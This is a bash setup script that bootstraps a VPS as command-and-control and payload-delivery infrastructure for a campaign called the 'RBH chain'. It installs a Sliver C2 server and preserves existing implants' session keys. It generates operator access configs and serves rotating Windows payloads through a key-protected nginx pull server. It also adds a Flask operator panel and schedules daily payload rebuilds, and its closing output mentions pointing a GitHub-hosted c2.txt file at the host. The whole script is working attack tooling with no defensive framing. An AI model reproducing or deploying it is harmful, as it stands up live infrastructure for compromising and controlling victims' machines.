#!/usr/bin/env bash
# setup.sh — full VPS bootstrap for the RBH chain.
#
# Run from the extracted kit root as root:
#     sudo ./setup.sh
#
# Installs the toolchain + sysroot, nginx, sliver (with the bundled server
# binary and ~/.sliver state so old implants keep their session keys), builds
# the first artifact set, publishes it, and enables the daily timer.

set -euo pipefail

KIT="$(cd "$(dirname "$0")" && pwd)"
BUILDER="/opt/rbh-builder"
SYSROOT_DIR="/opt/msvc-sysroot"
SYSROOT="$SYSROOT_DIR/windows-msvc-sysroot"
SYSHOST="https://github.com/trcrsired/windows-msvc-sysroot/releases/download/2026-11-06/windows-msvc-sysroot.tar.xz"

# shellcheck disable=SC1090
source "$KIT/config/campaign.conf"

[[ "$(id -u)" == "0" ]] || { echo "[!] run as root"; exit 1; }

echo "[+] packages"
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq clang lld llvm python3 nginx curl xz-utils openssl

echo "[+] sysroot (MSVC headers + static CRT + Windows SDK libs)"
if [[ ! -d "$SYSROOT" ]]; then
    mkdir -p "$SYSROOT_DIR"
    curl -sL -o "$SYSROOT_DIR/sysroot.tar.xz" "$SYSHOST"
    tar -xJf "$SYSROOT_DIR/sysroot.tar.xz" -C "$SYSROOT_DIR"
fi

echo "[+] toolchain at $BUILDER"
mkdir -p "$BUILDER"
cp -a "$KIT/src" "$BUILDER/" 2>/dev/null || true
for d in src tools config nginx systemd base sliver; do
    [[ -d "$KIT/$d" ]] && mkdir -p "$BUILDER/$d" && cp -a "$KIT/$d/." "$BUILDER/$d/"
done
for f in build.sh setup.sh README.md; do
    [[ -f "$KIT/$f" ]] && cp -a "$KIT/$f" "$BUILDER/"
done
chmod +x "$BUILDER/build.sh" "$BUILDER/tools/rotate.sh"

echo "[+] sliver"
# One instance owns the ports: any pre-existing daemon dies here, or the
# systemd unit bind-fails and crash-loops forever.
pkill -f 'sliver-server' 2>/dev/null || true
sleep 1
mkdir -p /opt/sliver /root/.sliver
install -m 0755 "$KIT/sliver/sliver-server_linux-amd64" /opt/sliver/sliver-server
if [[ -f "$KIT/sliver/sliver-home.tar.gz" && ! -f /root/.sliver/sliver.db ]]; then
    tar -xzf "$KIT/sliver/sliver-home.tar.gz" -C /root/.sliver
    echo "    restored /root/.sliver state (implant keys preserved)"
fi
install -m 0644 "$KIT/systemd/sliver.service" /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now sliver

# Operator client config — regenerated from the restored state so it pairs
# with the server's keys. lhost = this box's primary address; the operator
# points their sliver client at it (multiplayer listener 31337).
OHOST="$(hostname -I | awk '{print $1}')"
/opt/sliver/sliver-server operator -l "$OHOST" -n access -P all -s /root/.sliver/configs/
echo "    operator config: /root/.sliver/configs/access_${OHOST}.cfg"

echo "[+] nginx"
sed -e "s/RBH_CAMPAIGN_KEY_PLACEHOLDER/$KEY/" -e "s/RBH_PORT_PLACEHOLDER/$PORT/" \
    "$KIT/nginx/rbh.conf" > /etc/nginx/sites-available/rbh
ln -sf /etc/nginx/sites-available/rbh /etc/nginx/sites-enabled/rbh
rm -f /etc/nginx/sites-enabled/default
nginx -t
systemctl reload nginx
echo "    panel: http://<this-host>:$PORT/panel"

echo "[+] first build + publish"
mkdir -p /srv/payload "$BUILDER/build"
"$BUILDER/tools/rotate.sh"

echo "[+] operator panel"
apt-get install -y -qq python3-flask
mkdir -p "$BUILDER/logs" "$BUILDER/panel"
# Session secret for the panel's cookies.
if [[ ! -f "$BUILDER/panel/secret.key" ]]; then
    openssl rand -hex 32 > "$BUILDER/panel/secret.key"
    chmod 600 "$BUILDER/panel/secret.key"
fi
# Panel password: generate one if the config ships without.
if ! grep -q '^PANEL_PASSWORD=..' "$BUILDER/config/campaign.conf"; then
    PANEL_PW="$(openssl rand -hex 12)"
    sed -i "s|^PANEL_PASSWORD=.*|PANEL_PASSWORD=$PANEL_PW|" "$BUILDER/config/campaign.conf"
    echo "    panel password: $PANEL_PW   (also in /opt/rbh-builder/config/campaign.conf)"
fi
install -m 0644 "$KIT/systemd/rbh-panel.service" /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now rbh-panel

echo "[+] daily timer"
install -m 0644 "$KIT/systemd/rbh-rotate.service" /etc/systemd/system/
install -m 0644 "$KIT/systemd/rbh-rotate.timer" /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now rbh-rotate.timer

echo
echo "[+] setup complete"
echo "    pull server : http://<this-host>:$PORT  (X-RBH-Key: $KEY)"
echo "    panel       : http://<this-host>:$PORT/panel"
echo "    sliver c2   : port $C2_PORT (point GitHub c2.txt at this host)"
echo "    manifest    : /srv/payload/manifest.txt"
echo "    rotate      : daily 03:17 UTC via rbh-rotate.timer"
